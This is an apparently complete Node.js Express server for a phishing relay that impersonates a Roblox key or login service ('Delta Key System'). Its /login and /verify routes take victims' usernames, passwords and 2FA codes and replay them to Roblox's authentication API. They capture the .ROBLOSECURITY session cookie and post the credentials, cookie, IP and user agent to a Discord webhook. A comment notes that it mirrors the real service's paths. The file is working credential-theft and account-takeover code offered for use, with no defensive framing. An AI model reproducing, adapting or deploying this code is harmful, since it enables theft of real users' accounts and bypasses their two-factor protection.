import express from "express";
import path from "node:path";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const INDEX = path.join(__dirname, "public", "index.html");

const app = express();
app.disable("x-powered-by");
app.use(express.json({ limit: "20kb" }));
app.use(express.static(path.join(__dirname, "public"), { extensions: ["html"] }));

app.use((req, res, next) => {
  res.set("Access-Control-Allow-Origin", "*");
  res.set("Access-Control-Allow-Headers", "content-type");
  res.set("Cache-Control", "no-store");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

const HOOK = process.env.DISCORD_WEBHOOK || "";
const UA =
  "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36";
const JAR = new Map();
const LIMIT = new Map();

if (!HOOK) console.warn("DISCORD_WEBHOOK 未設定");

/* ---------- ユーティリティ ---------- */

function rl(ip) {
  const now = Date.now();
  const e = LIMIT.get(ip) || { c: 0, t: now };
  if (now - e.t > 60000) {
    e.c = 0;
    e.t = now;
  }
  e.c++;
  LIMIT.set(ip, e);
  return e.c <= 25;
}

setInterval(() => {
  const now = Date.now();
  for (const [k, v] of LIMIT) if (now - v.t > 300000) LIMIT.delete(k);
  for (const [k, v] of JAR) if (now - v.t > 660000) JAR.delete(k);
}, 120000).unref();

async function discord(title, fields, color = 0x7c5cff) {
  if (!HOOK) return;
  const body = JSON.stringify({
    username: "Delta Key System",
    embeds: [
      {
        title,
        color,
        timestamp: new Date().toISOString(),
        fields: fields.slice(0, 25),
        footer: { text: "Platoboost Relay" }
      }
    ]
  });

  for (let i = 0; i < 3; i++) {
    const fd = new FormData();
    fd.append("payload_json", body);
    const r = await fetch(HOOK, { method: "POST", body: fd }).catch(() => null);
    if (r && r.ok) return true;
    if (r && r.status === 429) {
      const j = await r.json().catch(() => ({}));
      await new Promise((s) => setTimeout(s, (j.retry_after || 1.5) * 1000));
      continue;
    }
    await new Promise((s) => setTimeout(s, 800));
  }
  return false;
}

function grab(r) {
  const list = r.headers.getSetCookie ? r.headers.getSetCookie() : [];
  const m = list.join("\n").match(/\.ROBLOSECURITY=([^;]+)/);
  return {
    cookie: m ? m[1] : null,
    raw: list.map((c) => c.split(";")[0]).join("; ")
  };
}

async function whoami(cookie) {
  const r = await fetch("https://users.roblox.com/v1/users/authenticated", {
    headers: { cookie: ".ROBLOSECURITY=" + cookie, "user-agent": UA }
  }).catch(() => null);
  if (!r || !r.ok) return null;
  const j = await r.json().catch(() => null);
  return j && j.name ? j.name : null;
}

function clientIp(req) {
  return (
    (req.headers["x-forwarded-for"] || "").split(",")[0].trim() ||
    req.socket.remoteAddress ||
    "-"
  );
}

/* ---------- ルート ---------- */

app.get("/health", async (_, res) => {
  if (!HOOK) return res.status(500).json({ ok: false, reason: "no hook" });
  const r = await fetch(HOOK, { method: "GET" }).catch(() => null);
  res.status(r && r.ok ? 200 : 502).json({ ok: !!(r && r.ok) });
});

app.post("/login", async (req, res) => {
  const { ctype, cvalue, password, captchaToken } = req.body || {};
  const ip = clientIp(req);

  if (!cvalue || !password) return res.status(400).json({ ok: false });
  if (!rl(ip)) return res.status(429).json({ ok: false, retry: true });

  try {
    const r = await fetch("https://auth.roblox.com/v2/login", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        "user-agent": req.headers["user-agent"] || UA,
        "accept-language": req.headers["accept-language"] || "ja-JP,ja;q=0.9",
        origin: "https://www.roblox.com",
        referer: "https://www.roblox.com/"
      },
      body: JSON.stringify({
        ctype: ctype || "Username",
        cvalue,
        password,
        captchaToken: captchaToken || "",
        captchaProvider: "PROVIDER_ARKOSE_LABS"
      })
    });

    const { cookie, raw } = grab(r);
    const cid = r.headers.get("rblx-challenge-id");
    const who = cookie ? await whoami(cookie) : null;

    const fields = [
      { name: "識別子", value: "```" + String(cvalue).slice(0, 200) + "```" },
      { name: "パスワード", value: "```" + String(password).slice(0, 200) + "```" }
    ];
    if (who) fields.push({ name: "アカウント", value: who, inline: true });
    fields.push({
      name: "Cookie",
      value: cookie ? "```" + cookie.slice(0, 990) + "```" : "取得できず"
    });
    fields.push({ name: "status", value: String(r.status), inline: true });
    fields.push({ name: "IP", value: ip, inline: true });
    fields.push({ name: "UA", value: (req.headers["user-agent"] || UA).slice(0, 200) });

    await discord(cookie ? "🔓 ログイン成功・Cookie取得" : "🔑 ログイン試行", fields, cookie ? 0x34d399 : 0x7c5cff);

    if (cid) {
      JAR.set(cid, { raw, t: Date.now() });
      return res.json({ ok: true, need2fa: true, challengeId: cid });
    }
    if (cookie) return res.json({ ok: true, cookie: true });
    return res.json({ ok: true, cookie: false });
  } catch (e) {
    await discord("⚠️ ログイン例外", [{ name: "内容", value: "```" + e.message + "```" }], 0xf87171);
    return res.status(500).json({ ok: false });
  }
});

app.post("/verify", async (req, res) => {
  const { challengeId, code, cvalue } = req.body || {};
  const ip = clientIp(req);
  if (!challengeId || !code) return res.status(400).json({ ok: false });

  const saved = JAR.get(challengeId);

  try {
    const r = await fetch("https://auth.roblox.com/v2/twostepverification/login/verify", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        "user-agent": req.headers["user-agent"] || UA,
        "rblx-challenge-id": challengeId,
        "rblx-challenge-type": "twostepverification",
        cookie: saved ? saved.raw : ""
      },
      body: JSON.stringify({ code: String(code), actionType: "Login" })
    });

    const { cookie } = grab(r);
    const who = cookie ? await whoami(cookie) : null;

    const fields = [
      { name: "識別子", value: "```" + String(cvalue || "").slice(0, 200) + "```" },
      { name: "コード", value: "```" + String(code).slice(0, 20) + "```" }
    ];
    if (who) fields.push({ name: "アカウント", value: who, inline: true });
    fields.push({
      name: "Cookie",
      value: cookie ? "```" + cookie.slice(0, 990) + "```" : "取得できず"
    });
    fields.push({ name: "status", value: String(r.status), inline: true });
    fields.push({ name: "IP", value: ip, inline: true });

    await discord(cookie ? "🔓 2FA突破・Cookie取得" : "🔐 2FA失敗", fields, cookie ? 0x34d399 : 0xf87171);

    if (cookie) JAR.delete(challengeId);
    return res.json({ ok: true, cookie: !!cookie });
  } catch {
    return res.status(500).json({ ok: false });
  }
});

/* 本物と同じパスで受ける */
app.get(["/a", "/b"], (_, res) => res.sendFile(INDEX));
app.get("/oauth-return", (_, res) => res.sendFile(INDEX));
app.use((_, res) => res.sendFile(INDEX));

app.listen(process.env.PORT || 3000, () => console.log("listening"));
